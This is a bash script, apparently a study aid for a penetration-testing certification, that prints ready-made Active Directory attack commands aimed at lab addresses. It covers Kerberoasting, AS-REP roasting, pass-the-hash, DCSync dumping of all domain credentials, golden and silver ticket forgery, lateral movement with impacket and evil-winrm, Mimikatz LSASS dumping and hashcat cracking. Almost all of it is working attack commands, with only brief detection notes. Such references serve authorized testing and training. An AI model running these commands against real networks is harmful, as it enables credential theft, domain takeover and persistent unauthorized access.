#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Active Directory Attack Helper
#
# Usage:
#   ./ad_attack_helper.sh [section]
#
# Sections: kerberoast | asrep | pth | dcsync | golden |
#           silver | lateral | all
#
# Ready-to-use AD attack commands over proxychains.
# Authorized lab/assessment environments only.
# ============================================================

set -u

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; RED='\033[0;31m'; NC='\033[0m'

banner() {
    echo -e "${CYAN}"
    echo "============================================================"
    echo "         CPENT AD ATTACK COMMAND REFERENCE"
    echo "============================================================"
    echo -e "${NC}"
}

section() { echo -e "\n${GREEN}═══ $1 ═══${NC}\n"; }
cmd()     { echo -e "  ${YELLOW}\$ ${NC}$1"; }
note()    { echo -e "  ${BLUE}[*]${NC} $1"; }
warn()    { echo -e "  ${RED}[!]${NC} $1"; }

show_kerberoast() {
    section "KERBEROASTING (crack service-account passwords)"

    note "Requires: any valid domain user credential"
    note "Request TGS tickets for accounts with SPNs → crack offline"
    echo
    cmd "proxychains GetUserSPNs.py lab.com/user:'Passw0rd!' -dc-ip 172.16.20.5 -request"
    cmd "proxychains GetUserSPNs.py lab.com/user:'Passw0rd!' -dc-ip 172.16.20.5 -request -outputfile tgs.hash"
    echo
    note "Crack with hashcat:"
    cmd "hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt"
    cmd "hashcat -m 13100 tgs.hash /usr/share/wordlists/rockyou.txt --rules-file /usr/share/hashcat/rules/best64.rule"
    echo
    note "Crack with john:"
    cmd "john tgs.hash --wordlist=/usr/share/wordlists/rockyou.txt"
    echo
    note "PowerShell (from domain-joined host):"
    cmd ". .\\Invoke-Kerberoast.ps1 ; Invoke-Kerberoast -OutputFormat hashcat | Select Hash | Out-File tgs.hash"
}

show_asrep() {
    section "AS-REP ROASTING (pre-auth disabled accounts)"

    note "No valid credential needed — just a username list"
    echo
    cmd "proxychains GetNPUsers.py lab.com/ -usersfile users.txt -no-pass -dc-ip 172.16.20.5"
    cmd "proxychains GetNPUsers.py lab.com/ -usersfile users.txt -no-pass -dc-ip 172.16.20.5 -format hashcat -outputfile asrep.hash"
    echo
    note "Crack with hashcat:"
    cmd "hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt"
    echo
    note "PowerShell:"
    cmd "Get-ADUser -Filter {DoesNotRequirePreAuth -eq \$True} | Select SamAccountName"
}

show_pth() {
    section "PASS-THE-HASH / PASS-THE-PASSWORD (lateral movement)"

    note "With NTLM hash (no password needed):"
    echo
    cmd "proxychains psexec.py -hashes :<NTLM> lab.com/administrator@172.16.20.20"
    cmd "proxychains wmiexec.py -hashes :<NTLM> lab.com/administrator@172.16.20.20"
    cmd "proxychains smbexec.py -hashes :<NTLM> lab.com/administrator@172.16.20.20"
    cmd "proxychains evil-winrm -i 172.16.20.20 -u administrator -H <NTLM>"
    echo
    note "With password:"
    cmd "proxychains psexec.py lab.com/administrator:'Passw0rd!'@172.16.20.20"
    cmd "proxychains wmiexec.py lab.com/administrator:'Passw0rd!'@172.16.20.20"
    cmd "proxychains evil-winrm -i 172.16.20.20 -u administrator -p 'Passw0rd!'"
    echo
    note "CrackMapExec for mass spraying:"
    cmd "proxychains crackmapexec smb 172.16.20.0/24 -u administrator -H <NTLM>"
    cmd "proxychains crackmapexec smb 172.16.20.0/24 -u administrator -p 'Passw0rd!'"
    cmd "proxychains crackmapexec smb 172.16.20.0/24 -u users.txt -p passwords.txt --no-bruteforce"
    echo
    note "RDP:"
    cmd "proxychains xfreerdp /v:172.16.20.20 /u:administrator /pth:<NTLM>"
    cmd "proxychains xfreerdp /v:172.16.20.20 /u:administrator /p:'Passw0rd!'"
}

show_dcsync() {
    section "DCSYNC (dump all domain credentials)"

    note "Requires: DA, Enterprise Admin, or DC Replication rights"
    echo
    note "Dump everything:"
    cmd "proxychains secretsdump.py lab.com/administrator:'Passw0rd!'@172.16.20.5 -just-dc"
    echo
    note "Dump with hash:"
    cmd "proxychains secretsdump.py -hashes :<NTLM> lab.com/administrator@172.16.20.5 -just-dc"
    echo
    note "Dump specific user (krbtgt for Golden Ticket):"
    cmd "proxychains secretsdump.py -just-dc-user krbtgt lab.com/administrator:'Passw0rd!'@172.16.20.5"
    echo
    note "Dump local SAM (from any compromised host):"
    cmd "proxychains secretsdump.py administrator:'Passw0rd!'@172.16.20.20"
    echo
    note "Mimikatz DCSync (from compromised Windows):"
    cmd "mimikatz # lsadump::dcsync /user:krbtgt"
    cmd "mimikatz # lsadump::dcsync /user:administrator"
}

show_golden() {
    section "GOLDEN TICKET (forge TGT — domain persistence)"

    note "Requires: krbtgt NTLM hash + Domain SID"
    echo
    note "Get krbtgt hash via DCSync:"
    cmd "proxychains secretsdump.py -just-dc-user krbtgt lab.com/administrator@172.16.20.5"
    echo
    note "Get Domain SID:"
    cmd "proxychains lookupsid.py lab.com/administrator:'Passw0rd!'@172.16.20.5"
    echo
    note "Mimikatz — forge and inject:"
    cmd "kerberos::golden /user:Administrator /domain:lab.com /sid:<DOMAIN-SID> /krbtgt:<KRBTGT-NTLM> /ptt"
    echo
    note "Impacket — forge a ticket:"
    cmd "ticketer.py -nthash <KRBTGT-NTLM> -domain-sid <DOMAIN-SID> -domain lab.com Administrator"
    cmd "export KRB5CCNAME=Administrator.ccache"
    cmd "proxychains psexec.py -k -no-pass lab.com/administrator@DC.lab.com"
    echo
    warn "Detection/remediation: rotate krbtgt password TWICE to invalidate"
    warn "Monitor: abnormal TGT lifetimes, DCSync from non-DCs"
}

show_silver() {
    section "SILVER TICKET (forge service ticket — single service)"

    note "Requires: service account NTLM hash + Domain SID + SPN"
    echo
    note "Mimikatz:"
    cmd "kerberos::golden /user:Administrator /domain:lab.com /sid:<DOMAIN-SID> /target:host.lab.com /service:cifs /rc4:<SVC-NTLM> /ptt"
    echo
    note "Common service names: cifs, http, mssql, host, ldap, wsman"
    echo
    note "Impacket:"
    cmd "ticketer.py -nthash <SVC-NTLM> -domain-sid <DOMAIN-SID> -domain lab.com -spn cifs/host.lab.com Administrator"
    cmd "export KRB5CCNAME=Administrator.ccache"
    cmd "proxychains smbclient.py -k -no-pass lab.com/administrator@host.lab.com"
}

show_lateral() {
    section "LATERAL MOVEMENT TECHNIQUES"

    note "WinRM (port 5985/5986):"
    cmd "proxychains evil-winrm -i 172.16.20.20 -u administrator -H <NTLM>"
    echo
    note "PSExec (creates service):"
    cmd "proxychains psexec.py -hashes :<NTLM> lab.com/administrator@172.16.20.20"
    echo
    note "WMIExec (no service, stealthier):"
    cmd "proxychains wmiexec.py -hashes :<NTLM> lab.com/administrator@172.16.20.20"
    echo
    note "SMBExec:"
    cmd "proxychains smbexec.py -hashes :<NTLM> lab.com/administrator@172.16.20.20"
    echo
    note "ATExec (scheduled task):"
    cmd "proxychains atexec.py -hashes :<NTLM> lab.com/administrator@172.16.20.20 'whoami'"
    echo
    note "Mimikatz — dump creds from LSASS on compromised host:"
    cmd "privilege::debug"
    cmd "sekurlsa::logonpasswords    # plaintext, NTLM, Kerberos tickets"
    cmd "lsadump::sam                # local SAM hashes"
    echo
    note "HASHCAT MODES QUICK REFERENCE:"
    echo "  1000   — NTLM"
    echo "  13100  — Kerberoast (TGS-REP)"
    echo "  18200  — AS-REP roast"
    echo "  5600   — NTLMv2"
    echo "  3000   — LM"
}

usage() {
    banner
    echo "Usage: $0 [section]"
    echo
    echo "Sections:"
    echo "  kerberoast  Kerberoasting (TGS cracking)"
    echo "  asrep       AS-REP roasting"
    echo "  pth         Pass-the-Hash / lateral movement"
    echo "  dcsync      DCSync credential dump"
    echo "  golden      Golden Ticket persistence"
    echo "  silver      Silver Ticket persistence"
    echo "  lateral     All lateral movement techniques"
    echo "  all         Print everything"
    echo
}

main() {
    banner
    case "${1:-all}" in
        kerberoast) show_kerberoast ;;
        asrep)      show_asrep ;;
        pth)        show_pth ;;
        dcsync)     show_dcsync ;;
        golden)     show_golden ;;
        silver)     show_silver ;;
        lateral)    show_lateral ;;
        all)
            show_kerberoast; show_asrep; show_pth
            show_dcsync; show_golden; show_silver; show_lateral
            ;;
        *) usage; exit 1 ;;
    esac
}

main "$@"
